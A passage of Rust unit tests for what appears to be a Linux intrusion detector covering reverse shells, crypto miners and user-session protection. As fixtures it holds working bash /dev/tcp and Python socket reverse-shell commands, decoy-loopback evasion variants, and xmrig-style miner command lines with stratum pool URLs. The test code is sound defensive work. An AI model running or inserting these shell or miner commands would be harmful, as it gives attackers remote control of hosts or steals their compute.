        );
    }

    #[test]
    fn test_devtcp_private_target_matches_with_private_scope() {
        // LAN / Docker-bridge port probe: still a match (recorded) but
        // scoped Private so the detector demotes it to an alert.
        let cmd = join(&["bash ", "-i ", ">& ", "/dev/tcp/", "10.0.0.1/4444 0>&1"]);
        let m = match_reverse_shell(&cmd.to_lowercase()).expect("private target still matches");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Private));

        // The `timeout` port-probe shape from production, to a LAN host.
        let probe = join(&[
            "timeout 1 bash -c exec 3<>",
            "/dev/tcp/",
            "192.168.1.20/5432 && echo open >&3",
        ]);
        let m = match_reverse_shell(&probe.to_lowercase()).expect("bash_devtcp_exec");
        assert_eq!(m.name, "bash_devtcp_exec");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Private));

        // Loopback probe under timeout: no match at all.
        let local = join(&["timeout 1 bash -c exec 3<>", "/dev/tcp/", "127.0.0.1/8080"]);
        assert!(match_reverse_shell(&local.to_lowercase()).is_none());
    }

    #[test]
    fn test_devtcp_loopback_decoy_does_not_hide_public_target() {
        // Pre-v4, any loopback target anywhere in the cmdline skipped the
        // match. A decoy loopback reference must not hide a public target.
        let cmd = join(&[
            "bash -i >& ",
            "/dev/tcp/",
            "203.0.113.9/4444 0>&1 # ",
            "/dev/tcp/",
            "127.0.0.1/1",
        ]);
        let m = match_reverse_shell(&cmd.to_lowercase()).expect("must still match");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Public));
    }

    #[test]
    fn test_devtcp_unparseable_hosts_are_public() {
        // Quoted public host: quoting is stripped, still public.
        let quoted = join(&["bash -i >& ", "/dev/tcp/", "\"1.2.3.4\"/443 0>&1"]);
        let m = match_reverse_shell(&quoted.to_lowercase()).expect("quoted host matches");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Public));

        // Quoted loopback is still loopback (skipped as a health check).
        let ql = join(&["bash -i >& ", "/dev/tcp/", "'127.0.0.1'/8080 0>&1"]);
        assert!(match_reverse_shell(&ql.to_lowercase()).is_none());

        // Shell variable: cannot be resolved statically -> public.
        let var = join(&["bash -i >& ", "/dev/tcp/", "$IP/443 0>&1"]);
        let m = match_reverse_shell(&var.to_lowercase()).expect("variable host matches");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Public));

        // Decoy loopback plus a quoted public host -> public.
        let decoy = join(&[
            "bash -i >& ",
            "/dev/tcp/",
            "\"203.0.113.9\"/4444 0>&1 # ",
            "/dev/tcp/",
            "127.0.0.1/1",
        ]);
        let m = match_reverse_shell(&decoy.to_lowercase()).expect("decoy must still match");
        assert_eq!(m.devtcp_scope, Some(DevTcpScope::Public));

        // Partial quoting, escapes, empty host, and a missing port slash.
        for cmd in [
            join(&["bash -i >& ", "/dev/tcp/", "127.0.\"0.1\"/80 0>&1"]),
            join(&["bash -i >& ", "/dev/tcp/", "\\x31.2.3.4/80 0>&1"]),
            join(&["bash -i >& ", "/dev/tcp/", "/80 0>&1"]),
            join(&["bash -i >& ", "/dev/tcp/", "127.0.0.1"]),
        ] {
            assert_eq!(
                devtcp_scope(&cmd.to_lowercase()),
                Some(DevTcpScope::Public),
                "{cmd}"
            );
        }
        assert_eq!(devtcp_scope("echo hi"), None);
    }

    #[test]
    fn test_classify_devtcp_host() {
        assert_eq!(classify_devtcp_host("localhost"), DevTcpScope::Loopback);
        assert_eq!(classify_devtcp_host("127.0.0.53"), DevTcpScope::Loopback);
        assert_eq!(classify_devtcp_host("::1"), DevTcpScope::Loopback);
        assert_eq!(classify_devtcp_host("0.0.0.0"), DevTcpScope::Loopback);
        assert_eq!(classify_devtcp_host("172.17.0.2"), DevTcpScope::Private);
        assert_eq!(classify_devtcp_host("169.254.1.1"), DevTcpScope::Private);
        assert_eq!(classify_devtcp_host("8.8.8.8"), DevTcpScope::Public);
        assert_eq!(classify_devtcp_host("db"), DevTcpScope::Public);
    }

    // -- v4 WP-D miner evidence -------------------------------------------

    fn argv(parts: &[&str]) -> Vec<String> {
        parts.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn test_vllm_pooler_cmdline_is_not_a_miner() {
        let vllm = argv(&[
            "/usr/bin/python3",
            "/usr/local/bin/vllm",
            "serve",
            "/models/Octen/Octen-Embedding-4B",
            "--served-model-name",
            "octen-emb-4b-bf16",
            "--runner",
            "pooling",
            "--convert",
            "embed",
            "--pooler-config",
            "{\"pooling_type\": \"LAST\", \"normalize\": true}",
        ]);
        assert_eq!(match_miner_cmdline(&vllm), None);
    }

    #[test]
    fn test_claude_shell_snapshot_is_not_a_miner() {
        let claude = argv(&[
            "/bin/bash",
            "-c",
            "source /home/chris/.claude/shell-snapshots/snapshot-bash-1766-abc.sh 2>/dev/null \
             || true && \\builtin shopt -u extglob 2>/dev/null || true && eval \
             'grep -rn -- --pool src/ && ./run --pool 4 --threads 8 --algo-docs' \
             < /dev/null && pwd -P >| /tmp/claude-1a2b-cwd",
        ]);
        assert_eq!(match_miner_cmdline(&claude), None);
    }

    #[test]
    fn test_bare_pool_flag_is_not_a_miner() {
        assert_eq!(match_miner_cmdline(&argv(&["worker", "--pool", "8"])), None);
        assert_eq!(
            match_miner_cmdline(&argv(&["gunicorn", "--threads", "4", "app:app"])),
            None
        );
        // Pool-like -o without an algorithm flag is not enough on its own.
        assert_eq!(
            match_miner_cmdline(&argv(&["curl", "-o", "pool.json", "https://x/pool.json"])),
            None
        );
    }

    #[test]
    fn test_real_xmrig_cmdline_is_a_miner() {
        let xmrig = argv(&[
            "./xmrig",
            "-o",
            "pool.supportxmr.com:3333",
            "-u",
            "4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx",
            "--donate-level",
            "1",
            "-a",
            "rx/0",
        ]);
        assert!(match_miner_cmdline(&xmrig).is_some());
    }

    #[test]
    fn test_renamed_miner_with_stratum_is_a_miner() {
        let renamed = argv(&[
            "/dev/shm/.x/kworkerd",
            "-o",
            "stratum+tcp://203.0.113.50:14444",
            "-u",
            "wallet",
        ]);
        let why = match_miner_cmdline(&renamed).expect("stratum URL is miner evidence");
        assert!(why.contains("stratum"));

        // Same payload hidden inside a `sh -c` string.
        let via_sh = argv(&[
            "sh",
            "-c",
            "cd /tmp && ./systemd-helper --url=stratum+ssl://pool.example:443 -u w",
        ]);
        assert!(match_miner_cmdline(&via_sh).is_some());
    }

    #[test]
    fn test_pool_url_with_algo_flag_is_a_miner() {
        let m = argv(&[
            "./upd",
            "-o",
            "xmr.example.net:4444",
            "--algo=rx/0",
            "-u",
            "w",
        ]);
        assert!(match_miner_cmdline(&m).is_some());
        let m = argv(&["./upd", "--url", "pool.hashvault.pro:80", "-a", "rx/0"]);
        assert!(match_miner_cmdline(&m).is_some());
    }

    #[test]
    fn test_detect_crypto_miners_uses_token_matching() {
        let module = ProcessModule::with_uid_range(ProcessConfig::default(), (1000, 60000));
        let vllm = ProcInfo {
            pid: u32::MAX - 1,
            name: "python3".into(),
            exe: Some("/usr/bin/python3".into()),
            cmdline: argv(&[
                "/usr/bin/python3",
                "vllm",
                "serve",
                "m",
                "--runner",
                "pooling",
            ]),
            uid: 1000,
            ppid: 0,
            start_time: 0,
        };
        let renamed = ProcInfo {
            pid: u32::MAX - 2,
            name: "kworkerd".into(),
            exe: Some("/dev/shm/kworkerd".into()),
            cmdline: argv(&["/dev/shm/kworkerd", "-o", "stratum+tcp://203.0.113.50:3333"]),
            uid: 33,
            ppid: 0,
            start_time: 0,
        };
        let threats = module.detect_crypto_miners(&[vllm, renamed]);
        assert_eq!(threats.len(), 1);
        assert_eq!(threats[0].details.get("name").unwrap(), "kworkerd");
    }

    // -- v4 WP-D user-session protection -----------------------------------

    /// A trusted (root-owned system) exe.
    fn sys_exe(path: &str) -> Option<ExeInfo> {
        Some(ExeInfo {
            path: path.into(),
            owner_uid: 0,
            trusted_system: true,
        })
    }

    /// A user-owned, untrusted exe.
    fn user_exe(path: &str, uid: u32) -> Option<ExeInfo> {
        Some(ExeInfo {
            path: path.into(),
            owner_uid: uid,
            trusted_system: false,
        })
    }

    fn pn(ppid: u32, comm: &str, exe: Option<ExeInfo>) -> ProcNode {
        ProcNode {
            ppid,
            comm: comm.into(),
            exe,
        }
    }

    fn fake_table(entries: Vec<(u32, ProcNode)>) -> impl Fn(u32) -> Option<ProcNode> {
        let map: std::collections::HashMap<u32, ProcNode> = entries.into_iter().collect();
        move |pid| map.get(&pid).cloned()
    }

    #[test]
    fn session_found_for_a_process_that_already_exited() {
        // gnome-terminal-(2000) -> bash(2001) -> claude(2002) -> backend.test
        // (2003), which exited before it was judged: no /proc entry left.
        let live = fake_table(vec![
            (1, pn(0, "systemd", None)),
            (
                2000,
                pn(
                    1,
                    "gnome-terminal-",
                    sys_exe("/usr/libexec/gnome-terminal-server"),
                ),
            ),
            (2001, pn(2000, "bash", None)),
            (2002, pn(2001, "claude", None)),
        ]);
        let gone = ProcInfo {
            pid: 2003,
            name: "backend.test".into(),
            exe: Some("/tmp/go-build1/b141/backend.test".into()),
            cmdline: vec![],
            uid: 1000,
            ppid: 2002,
            start_time: 99,
        };
        assert_eq!(find_session_ancestor(2003, &live), None, "live view alone");
        assert_eq!(
            session_ancestor_of(&gone, &live).as_deref(),
            Some("gnome-terminal-")
        );
        // An exited process under sshd still gets no protection.
        let ssh = fake_table(vec![
            (1, pn(0, "systemd", None)),
            (500, pn(1, "sshd", sys_exe("/usr/sbin/sshd"))),
            (2000, pn(500, "bash", None)),
        ]);
        let gone_ssh = ProcInfo { ppid: 2000, ..gone };
        assert_eq!(session_ancestor_of(&gone_ssh, &ssh), None);
    }

    #[test]
    fn go_from_an_unpacked_tarball_in_home_is_a_build_tool() {
        let home = Some("/home/chris");
        let go = |path: &str, uid| pn(1, "go", user_exe(path, uid));
        assert!(is_verified_build_tool(
            &go("/home/chris/.local/go-install/go/bin/go", 1000),
            1000,
            home
        ));
        // Another user's binary, a renamed file, or outside home: no.
        assert!(!is_verified_build_tool(
            &go("/home/chris/.local/go-install/go/bin/go", 1001),
            1000,
            home
        ));
        assert!(!is_verified_build_tool(
            &go("/home/chris/Downloads/go/bin/gogo", 1000),
            1000,
            home
        ));
        assert!(!is_verified_build_tool(
            &go("/tmp/x/go/bin/go", 1000),
            1000,
            home
        ));
        assert!(!is_verified_build_tool(
            &go("/home/chris/a/../go/bin/go", 1000),
            1000,
            home
        ));
    }

    #[test]
    fn test_session_ancestor_found_through_terminal() {
        // systemd(1) -> gnome-terminal-(2000) -> bash -> go -> sweep.test
        let table = fake_table(vec![
            (1, pn(0, "systemd", None)),
            (
                2000,
                pn(
                    1,
                    "gnome-terminal-",
                    sys_exe("/usr/libexec/gnome-terminal-server"),
                ),
            ),
            (2001, pn(2000, "bash", None)),
            (2002, pn(2001, "go", None)),
            (2003, pn(2002, "sweep.test", None)),
        ]);
        assert_eq!(
            find_session_ancestor(2003, &table),
            Some("gnome-terminal-".to_string())
        );
    }

    #[test]
    fn test_session_ancestor_requires_trusted_exe() {
        // An attacker process renamed to "gnome-terminal-" with its exe in
        // $HOME / /tmp is not a session.
        let table = fake_table(vec![
            (
                49,
                pn(
                    1,
                    "gnome-terminal-",
                    user_exe("/tmp/.x/gnome-terminal-server", 1000),
                ),
            ),
            (50, pn(49, "miner", None)),
        ]);
        assert_eq!(find_session_ancestor(50, &table), None);
        // No exe information at all: not a session either.
        let table = fake_table(vec![
            (49, pn(1, "tmux: server", None)),
            (50, pn(49, "x", None)),
        ]);
        assert_eq!(find_session_ancestor(50, &table), None);
    }

    #[test]
    fn test_session_comm_must_bind_to_exe() {
        // comm "gnome-terminal-" whose exe is the (trusted) system python:
        // a python script renamed via prctl. Not a session.
        let table = fake_table(vec![
            (49, pn(1, "gnome-terminal-", sys_exe("/usr/bin/python3"))),
            (50, pn(49, "payload", None)),
        ]);
        assert_eq!(find_session_ancestor(50, &table), None);

        // comm "code" on a trusted exe with a different basename.
        let table = fake_table(vec![
            (49, pn(1, "code", sys_exe("/usr/bin/perl"))),
            (50, pn(49, "payload", None)),
        ]);
        assert_eq!(find_session_ancestor(50, &table), None);

        // Interpreters are rejected even when comm and exe agree.
        let table = fake_table(vec![
            (49, pn(1, "python3-term", sys_exe("/usr/bin/python3-term"))),
            (50, pn(49, "payload", None)),
        ]);
        assert_eq!(find_session_ancestor(50, &table), None);

        // Genuine bindings.
        for (comm, exe) in [
            ("code", "/usr/share/code/code"),
            ("tmux: server", "/usr/bin/tmux"),
            ("gnome-session-b", "/usr/libexec/gnome-session-binary"),
            ("xterm", "/usr/bin/xterm"),
            ("kitty", "/usr/lib/kitty/bin/kitty"),
        ] {
            let table = fake_table(vec![
                (49, pn(1, comm, sys_exe(exe))),
                (50, pn(49, "p", None)),
            ]);
            assert_eq!(
                find_session_ancestor(50, &table),
                Some(comm.to_string()),
                "{comm}"
            );
        }
    }

    #[test]
    fn test_sshd_anywhere_in_chain_disables_protection() {
        // sshd -> sshd-session -> bash -> tmux: server -> bash -> payload
        let table = fake_table(vec![
            (800, pn(1, "sshd", sys_exe("/usr/sbin/sshd"))),
            (
                801,
                pn(
                    800,
                    "sshd-session",
                    sys_exe("/usr/lib/openssh/sshd-session"),
                ),
            ),
            (802, pn(801, "bash", None)),
            (803, pn(802, "tmux: server", sys_exe("/usr/bin/tmux"))),
            (804, pn(803, "bash", None)),
            (805, pn(804, "payload", None)),
        ]);
        assert_eq!(find_session_ancestor(805, &table), None);

        // The same tmux started locally (from a terminal) is protected.
        let table = fake_table(vec![
            (
                700,
                pn(
                    1,
                    "gnome-terminal-",
                    sys_exe("/usr/libexec/gnome-terminal-server"),
                ),
            ),
            (803, pn(700, "tmux: server", sys_exe("/usr/bin/tmux"))),
            (804, pn(803, "bash", None)),
            (805, pn(804, "payload", None)),
        ]);
        assert_eq!(
            find_session_ancestor(805, &table),
            Some("tmux: server".into())
        );
    }

    #[test]
    fn test_systemd_user_is_not_a_session() {
        // Anything can be spawned under the user manager with
        // `systemd-run --user`.
        let table = fake_table(vec![
            (900, pn(1, "systemd", sys_exe("/usr/lib/systemd/systemd"))),
            (901, pn(900, "pm-bot-single", None)),
        ]);
        assert_eq!(find_session_ancestor(901, &table), None);
    }

    #[test]
    fn test_session_ancestor_walk_is_bounded_and_loop_safe() {
        // A self-referencing entry terminates (incomplete chain -> None).
        let table = fake_table(vec![(10, pn(11, "a", None)), (11, pn(11, "b", None))]);
        assert_eq!(find_session_ancestor(10, &table), None);
        // A two-node cycle terminates via the hop limit.
        let table = fake_table(vec![(20, pn(21, "x", None)), (21, pn(20, "y", None))]);
        assert_eq!(find_session_ancestor(20, &table), None);
        // An unreadable ancestor makes the chain incomplete -> not protected.
        let table = fake_table(vec![
            (30, pn(31, "kitty", sys_exe("/usr/bin/kitty"))),
            (32, pn(30, "p", None)),
        ]);
        assert_eq!(find_session_ancestor(32, &table), None);
        // A chain longer than 64 hops is not followed to the end.
        let mut rows = vec![(100, pn(1, "tmux: server", sys_exe("/usr/bin/tmux")))];
        for pid in 101..=200u32 {
            rows.push((pid, pn(pid - 1, "sh", None)));
        }
        let lookup = fake_table(rows);
        assert_eq!(find_session_ancestor(200, &lookup), None);
        assert_eq!(
            find_session_ancestor(150, &lookup),
            Some("tmux: server".into())
        );
    }

    #[test]
    fn test_is_interactive_session_names() {
        for c in [
            "gnome-session-b",
            "gnome-shell",
            "plasmashell",
            "tmux: server",
            "screen",
            "SCREEN",
            "code",
            "claude",
            "cursor",
            "gnome-terminal-",
            "xfce4-terminal",
            "konsole",
            "kitty",
            "alacritty",
            "wezterm-gui",
        ] {
            assert!(is_interactive_session(c), "{c} should be a session");
        }
        for c in [
            "systemd",
            "cron",
            "dockerd",
            "containerd-shim",
            "nginx",
            "bash",
            "sshd",
            "sshd-session",
            "login",
        ] {
            assert!(!is_interactive_session(c), "{c} is not a session");
        }
    }

    #[test]
    fn test_parse_login_defs_uid_range() {
        assert_eq!(parse_login_defs_uid_range(""), (1000, 60000));
        let defs = "# comment\nUID_MIN\t\t\t  500\nUID_MAX 29999\nSYS_UID_MIN 100\n";
        assert_eq!(parse_login_defs_uid_range(defs), (500, 29999));
        assert_eq!(parse_login_defs_uid_range("UID_MIN junk"), (1000, 60000));
    }

    #[test]
    fn test_protect_user_session_demotes_kill_to_alert() {
        let module = ProcessModule::with_uid_range(ProcessConfig::default(), (1000, 60000));
        let ev = || {
            ThreatEvent::new(ThreatType::SuspiciousBinary, "process", "t")
                .with_severity(ThreatSeverity::High)
        };

        let d = module.maybe_protect_user_session(ev(), 1000, Some("gnome-terminal-".into()));
        assert_eq!(d.severity, ThreatSeverity::Medium);
        assert_eq!(d.details.get("protected_user_session").unwrap(), "true");
        // The response engine keys its alert-only route off this tag.
        assert_eq!(d.details.get("degraded_by_dev_parent").unwrap(), "true");
        assert_eq!(d.details.get("severity_pre_demotion").unwrap(), "high");
        assert_eq!(
            d.details.get("session_ancestor").unwrap(),
            "gnome-terminal-"
        );

        // No session ancestor: untouched.
        let k = module.maybe_protect_user_session(ev(), 1000, None);
        assert_eq!(k.severity, ThreatSeverity::High);
        assert!(!k.details.contains_key("protected_user_session"));

        // Root, service accounts and nobody are never protected.
        for uid in [0u32, 33, 999, 65534] {
            let k = module.maybe_protect_user_session(ev(), uid, Some("sshd".into()));
            assert_eq!(
                k.severity,
                ThreatSeverity::High,
                "uid {uid} must not be protected"
            );
        }

        // High-confidence types stay kill-bound even inside a session.
        for (tt, sev) in [
            (ThreatType::ReverseShell, ThreatSeverity::Critical),
            (ThreatType::CryptoMiner, ThreatSeverity::High),
        ] {
            let e = ThreatEvent::new(tt.clone(), "process", "t").with_severity(sev);
            let k = module.maybe_protect_user_session(e, 1000, Some("gnome-terminal-".into()));
            assert_eq!(k.severity, sev, "{tt:?} must not be session-protected");
            assert!(!k.details.contains_key("protected_user_session"));
        }

        // Feature switch off.
        let cfg = ProcessConfig {
            protect_user_sessions: false,
            ..Default::default()
        };
        let off = ProcessModule::with_uid_range(cfg, (1000, 60000));
        let k = off.maybe_protect_user_session(ev(), 1000, Some("sshd".into()));
        assert_eq!(k.severity, ThreatSeverity::High);
    }

    #[test]
    fn test_dev_parent_allowlist_includes_build_tools() {
        let list = crate::config::schema::default_dev_parent_allowlist();
        for t in [
            "go", "cargo", "rustc", "make", "cmake", "ninja", "gradle", "mvn",
        ] {
            assert!(
                list.iter().any(|e| e == t),
                "{t} missing from dev_parent_allowlist"
            );
        }
        // Server runtimes must never demote: production web apps run under
        // them and a web-RCE reverse shell has to stay critical.
        for t in [
            "node", "npm", "pnpm", "yarn", "bun", "deno", "python3", "python",
        ] {
            assert!(
                !list.iter().any(|e| e == t),
                "{t} must NOT be in dev_parent_allowlist"
            );
        }
    }

    // -- v4 WP-D benign exec patterns --------------------------------------

    fn tmp_proc(exe: &str, uid: u32) -> ProcInfo {
        ProcInfo {
            pid: 4242,
            name: exe.rsplit('/').next().unwrap_or(exe).to_string(),
            exe: Some(exe.to_string()),
            cmdline: vec![exe.to_string()],
            uid,
            ppid: 7, // FakeView's parent node
            start_time: 0,
        }
    }

    /// Fake `/proc` for the build-artefact checks: every pid's parent is
    /// pid 7 (`parent_comm` running `parent_exe`); every flagged exe and its
    /// dir are owned by `owner`; every user's home is /home/chris.
    struct FakeView {
        parent_comm: &'static str,
        parent_exe: Option<ExeInfo>,
        owner: (u32, u32),
    }

    impl ProcView for FakeView {
        fn node(&self, pid: u32) -> Option<ProcNode> {
            Some(if pid == 7 {
                pn(1, self.parent_comm, self.parent_exe.clone())
            } else {
                pn(7, "child", None)
            })
        }
        fn exe_owners(&self, _pid: u32, _exe: &str) -> Option<(u32, u32)> {
            Some(self.owner)
        }
        fn home_dir(&self, _uid: u32) -> Option<String> {
            Some("/home/chris".into())
        }
    }

    /// `go` from the official tarball under /usr/local (trusted).
    fn go_view(owner: (u32, u32)) -> FakeView {
        FakeView {
            parent_comm: "go",
            parent_exe: sys_exe("/usr/local/go/bin/go"),
            owner,
        }
    }

    #[test]
    fn test_go_test_binaries_are_log_only_build_artifacts() {
        let module = ProcessModule::with_uid_range(ProcessConfig::default(), (1000, 60000));
        let views = [
            go_view((1000, 1000)),
            // User-installed toolchains, owned by the same uid.
            FakeView {
                parent_comm: "go",
                parent_exe: user_exe("/home/chris/sdk/go1.22.5/bin/go", 1000),
                owner: (1000, 1000),
            },
            FakeView {
                parent_comm: "cargo",
                parent_exe: user_exe(
                    "/home/chris/.rustup/toolchains/stable-x86_64-unknown-linux-gnu/bin/cargo",
                    1000,
                ),
                owner: (1000, 1000),
            },
        ];
        for view in &views {
            for exe in [
                "/tmp/go-build811811540/b274/sweep.test",
                "/tmp/go-build811811540/b001/files.test (deleted)",
                "/tmp/tmpab12cd/target/debug/deps/aegis-0123",
            ] {
                let threats = module.detect_suspicious_binaries_with(&[tmp_proc(exe, 1000)], view);
                assert_eq!(threats.len(), 1, "{exe}");
                let t = &threats[0];
                assert_eq!(t.severity, ThreatSeverity::Info, "{exe}");
                assert_eq!(t.details.get("benign_build_artifact").unwrap(), "true");
                assert_eq!(
                    t.details.get("build_tool_ancestor").unwrap(),
                    view.parent_comm
                );
                // Routed by severity (Info -> Log), not by the kill override.
                assert_eq!(t.details.get("degraded_by_dev_parent").unwrap(), "true");
            }
        }
        // Lookalike paths are flagged at full severity.
        let go = go_view((1000, 1000));
        for exe in [
            "/tmp/go-buildx/payload",
            "/tmp/evil/go-build1/x",
            "/dev/shm/go-build1/x",
        ] {
            let threats = module.detect_suspicious_binaries_with(&[tmp_proc(exe, 1000)], &go);
            assert_eq!(threats.len(), 1, "{exe}");
            assert_eq!(threats[0].severity, ThreatSeverity::High, "{exe}");
        }
    }

    #[test]
    fn test_build_artifact_requires_ownership_and_build_tool() {
        let module = ProcessModule::with_uid_range(ProcessConfig::default(), (1000, 60000));
        let exe = "/tmp/go-build1/b001/x.test";
        let cases = [
            // Binary owned by someone else (planted in world-writable /tmp).
            go_view((1001, 1000)),
            // Directory owned by someone else.
            go_view((1000, 0)),
            // Right owner, but no build tool in the ancestry.
            FakeView {
                parent_comm: "bash",
                parent_exe: sys_exe("/usr/bin/bash"),
                owner: (1000, 1000),
            },
            // A fake "go" (comm via prctl or a renamed binary) in /tmp.
            FakeView {
                parent_comm: "go",
                parent_exe: user_exe("/tmp/.x/go", 1000),
                owner: (1000, 1000),
            },
            // comm "go" but the exe is the system python (comm not bound).
            FakeView {
                parent_comm: "go",
                parent_exe: sys_exe("/usr/bin/python3.12"),
                owner: (1000, 1000),
            },
            // A toolchain-dir "go" owned by a different user.
            FakeView {
                parent_comm: "go",
                parent_exe: user_exe("/home/chris/go/bin/go", 1001),
                owner: (1000, 1000),
            },
            // A user-owned "go" outside the toolchain dirs.
            FakeView {
                parent_comm: "go",
                parent_exe: user_exe("/home/chris/Downloads/go", 1000),
                owner: (1000, 1000),
            },
            // No exe information for the ancestor.
            FakeView {
                parent_comm: "go",
                parent_exe: None,
                owner: (1000, 1000),
            },
        ];
        for view in &cases {
            let threats = module.detect_suspicious_binaries_with(&[tmp_proc(exe, 1000)], view);
            assert_eq!(threats.len(), 1);
            assert_eq!(
                threats[0].severity,
                ThreatSeverity::High,
                "{} {:?}",
                view.parent_comm,
                view.parent_exe
            );
            assert!(!threats[0].details.contains_key("benign_build_artifact"));
        }
    }

    #[test]
    fn test_benign_exec_not_honoured_for_service_accounts() {
        // www-data (33) dropping a payload under a go-build lookalike dir,
        // even with matching ownership and a trusted "go" parent.
        let module = ProcessModule::with_uid_range(ProcessConfig::default(), (1000, 60000));
        let view = go_view((33, 33));
        let threats = module
            .detect_suspicious_binaries_with(&[tmp_proc("/tmp/go-build1/b001/x.test", 33)], &view);
        assert_eq!(threats.len(), 1);
        assert_eq!(threats[0].severity, ThreatSeverity::High);
    }

    #[test]
    fn test_invalid_benign_pattern_is_skipped() {
        let cfg = ProcessConfig {
            benign_exec_patterns: vec!["([".into(), r"^/tmp/ok/".into()],
            ..Default::default()
        };
        let module = ProcessModule::with_uid_range(cfg, (1000, 60000));
        assert_eq!(module.benign_exec.len(), 1);
        assert!(module.matches_benign_pattern("/tmp/ok/bin", 1000));
    }

    #[test]
    fn test_python_classic_reverse_shell_matches() {
        // Real Python reverse shell: socket + os.dup2 + pty.spawn(/bin/sh).
        // Assembled from fragments to keep static scanners quiet.
        let cmd = join(&[
            "python3 -c \"import socket,os,pty;",
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);",
            "s.connect(('10.0.0.1',4444));",
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);",
            "pty.spawn('/bin/sh')\"",
        ]);
        let m = match_reverse_shell(&cmd.to_lowercase());
        assert!(m.is_some(), "Classic python reverse shell should match");
        assert_eq!(m.unwrap().name, "python_reverse_shell");
    }

    #[test]
    fn test_incident_20260509_benign_loopback_does_not_match() {
        // The exact pattern from incident 20260509004453373-1434.
        let cmd = join(&[
            "python3 -c 'import socket, threading, time; PORT=0; ",
            "sk=socket.socket(); sk.bind((\"127.0.0.1\",0)); ",
            "print(sk.getsockname())'",
        ]);
        assert!(
            match_reverse_shell(&cmd.to_lowercase()).is_none(),
            "Benign loopback bind/port-finding script must NOT match: {}",
            cmd
        );
    }

    #[test]
    fn test_lone_import_socket_does_not_match() {
        let benign = [
            "python3 -c 'import socket; print(socket.gethostname())'".to_string(),
            "python3 -m http.server".to_string(),
            "python3 -c 'import socket, ssl; ctx=ssl.create_default_context()'".to_string(),
            "python3 /usr/bin/certbot certificates".to_string(),
        ];
        for cmd in &benign {
            assert!(
                match_reverse_shell(&cmd.to_lowercase()).is_none(),
                "Benign script must not match: {}",
                cmd
            );
        }
    }

    #[test]
    fn test_dev_parent_demotion() {
        let mut config = ProcessConfig::default();
        config.dev_parent_allowlist = vec!["claude".into(), "code".into()];
        let module = ProcessModule::new(config);

        let event = ThreatEvent::new(ThreatType::ReverseShell, "process", "test")
            .with_severity(ThreatSeverity::Critical);
        let set: std::collections::HashSet<String> = ["claude".to_string(), "code".to_string()]
            .into_iter()
            .collect();
        let demoted = module.maybe_demote_for_dev_parent(event, &set, &["claude".to_string()]);
        assert_eq!(demoted.severity, ThreatSeverity::Medium);
        assert_eq!(
            demoted
                .details
                .get("degraded_by_dev_parent")
                .map(String::as_str),
            Some("true")
        );

        let event2 = ThreatEvent::new(ThreatType::ReverseShell, "process", "test")
            .with_severity(ThreatSeverity::Critical);
        let kept = module.maybe_demote_for_dev_parent(event2, &set, &["sshd".to_string()]);
        assert_eq!(kept.severity, ThreatSeverity::Critical);
        assert!(!kept.details.contains_key("degraded_by_dev_parent"));
    }

    #[test]
    fn test_dev_parent_demotion_via_grandparent_ancestry() {
        // The backfill_13f.py incident: process tree is `claude -> uv ->
        // python3`. The immediate parent (`uv`) is NOT a dev tool, but an
        // ancestor (`claude`) is. Must demote kill->alert.
        let mut config = ProcessConfig::default();
        config.dev_parent_allowlist = vec!["claude".into()];
        let module = ProcessModule::new(config);

        let set: std::collections::HashSet<String> = ["claude".to_string()].into_iter().collect();
        let event = ThreatEvent::new(ThreatType::ReverseShell, "process", "test")
            .with_severity(ThreatSeverity::Critical);
        // immediate parent first: uv (launcher), then claude (dev tool).
        let ancestry = vec!["uv".to_string(), "claude".to_string()];
        let demoted = module.maybe_demote_for_dev_parent(event, &set, &ancestry);
        assert_eq!(
            demoted.severity,
            ThreatSeverity::Medium,
            "a dev tool anywhere in the ancestry must demote, not just the immediate parent"
        );
        assert_eq!(
            demoted
                .details
                .get("dev_parent_ancestor")
                .map(String::as_str),
            Some("claude")
        );

        // No dev tool anywhere in the chain → stays critical.
        let event2 = ThreatEvent::new(ThreatType::ReverseShell, "process", "test")
            .with_severity(ThreatSeverity::Critical);
        let no_dev = vec!["uv".to_string(), "bash".to_string(), "sshd".to_string()];
        let kept = module.maybe_demote_for_dev_parent(event2, &set, &no_dev);
        assert_eq!(kept.severity, ThreatSeverity::Critical);
    }

    #[test]
    fn test_interpreters_excluded_from_socket_fd_heuristic() {
        // python/perl/ruby/php must NOT be bare-socket-FD flaggable — they are
        // only reachable via the precise cmdline signature path. True shells
        // and netcat-style binaries remain socket-FD flaggable.
        for interp in INTERPRETER_NAMES {
            assert!(
                !TRUE_SHELL_NAMES.contains(interp),
                "{} must be excluded from the socket-FD reverse-shell heuristic",
                interp
            );
        }
        for sh in ["bash", "sh", "nc", "ncat", "socat"] {
            assert!(
                TRUE_SHELL_NAMES.contains(&sh),
                "{} must remain socket-FD flaggable",
                sh
            );
        }
        // A genuine python reverse shell is still caught by the cmdline path.
        let evil = "python3 -c 'import socket,subprocess,os;s=socket.socket();\
            s.connect((\"10.0.0.1\",4444));os.dup2(s.fileno(),0);\
            subprocess.call([\"/bin/sh\",\"-i\"])'";
        assert!(
            match_reverse_shell(&evil.to_lowercase()).is_some(),
            "real python reverse shell must still match via cmdline signature"
        );
    }

    #[test]
    fn test_process_ancestry_names_walks_chain() {
        // Smoke test against the real tree: the test process has at least one
        // ancestor (the test runner / shell), and the walk terminates.
        let names = process_ancestry_names(std::process::id(), 16);
        assert!(
            names.len() <= 16,
            "ancestry walk must respect the depth bound"
        );
    }

    #[test]
    fn test_dev_parent_strict_mode_disables_demotion() {
        let mut config = ProcessConfig::default();
        config.dev_parent_allowlist = vec!["claude".into()];
        config.strict_under_dev_tools = true;
        let module = ProcessModule::new(config);

        let event = ThreatEvent::new(ThreatType::ReverseShell, "process", "test")
            .with_severity(ThreatSeverity::Critical);
        let set: std::collections::HashSet<String> = ["claude".to_string()].into_iter().collect();
        let kept = module.maybe_demote_for_dev_parent(event, &set, &["claude".to_string()]);
        assert_eq!(
            kept.severity,
            ThreatSeverity::Critical,
            "strict_under_dev_tools must disable demotion"
        );
